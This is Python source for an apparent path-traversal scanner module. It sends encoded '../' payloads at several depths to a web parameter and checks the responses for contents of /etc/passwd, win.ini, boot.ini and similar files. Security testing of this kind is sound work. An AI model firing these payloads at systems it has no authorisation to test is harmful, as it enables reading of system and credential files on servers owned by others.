from loguru import logger as log

TRAVERSAL_PREFIXES = [
    "../",
    "..\\",
    "..%2f",
    "..%252f",
    "%2e%2e%2f",
    "%2e%2e/",
    "....//",
    "..%5c",
]

# Files that exist relative to common base dirs (Windows + Linux)
TARGET_FILES = {
    "linux_passwd": (["etc/passwd"], ["root:x:0:0", "root:*:", "/bin/bash", "/bin/sh"]),
    "linux_hosts": (["etc/hosts"], ["127.0.0.1", "localhost"]),
    "win_ini": (["windows/win.ini"], ["[extensions]", "[fonts]", "for 16-bit app support"]),
    "win_boot": (["boot.ini"], ["[boot loader]", "multi(0)disk(0)"]),
    "local_secret": (["secret.txt"], ["root:x:0:0"]),
    "local_passwd_sim": (["pages/passwd_sim.txt"], ["root:x:0:0"]),
}


class PathDetector:
    def __init__(self, requester, cfg):
        self.req = requester
        self.cfg = cfg

    async def _send(self, method, url, param, payload, params):
        p = dict(params)
        p[param] = payload
        if method == "GET":
            return await self.req.request("GET", url, params=p)
        return await self.req.request(method, url, data=p)

    async def _baseline(self, method, url, param, params):
        for _ in range(3):
            r = await self._send(method, url, param, "test", params)
            if r:
                return r
        return None

    async def scan(self, method, url, param, params) -> list:
        findings = []
        baseline = await self._baseline(method, url, param, params)
        if not baseline:
            return findings
        base_text = baseline["text"]

        for depth in (1, 2, 3, 5):
            for prefix in TRAVERSAL_PREFIXES:
                for _name, (paths, markers) in TARGET_FILES.items():
                    for target in paths:
                        trail = prefix * depth + target
                        r = await self._send(method, url, param, trail, params)
                        if not r:
                            continue
                        scrubbed = r["text"].replace(trail, "")
                        for marker in markers:
                            if marker in scrubbed and marker not in base_text:
                                findings.append({
                                    "param": param,
                                    "type": "path-traversal",
                                    "payload": trail,
                                    "detection": "output",
                                    "marker": marker,
                                    "file": target,
                                    "url": url,
                                    "method": method,
                                })
                                log.success(
                                    f"[path-traversal] param={param} file={target} marker={marker}"
                                )
                                return findings
        return findings
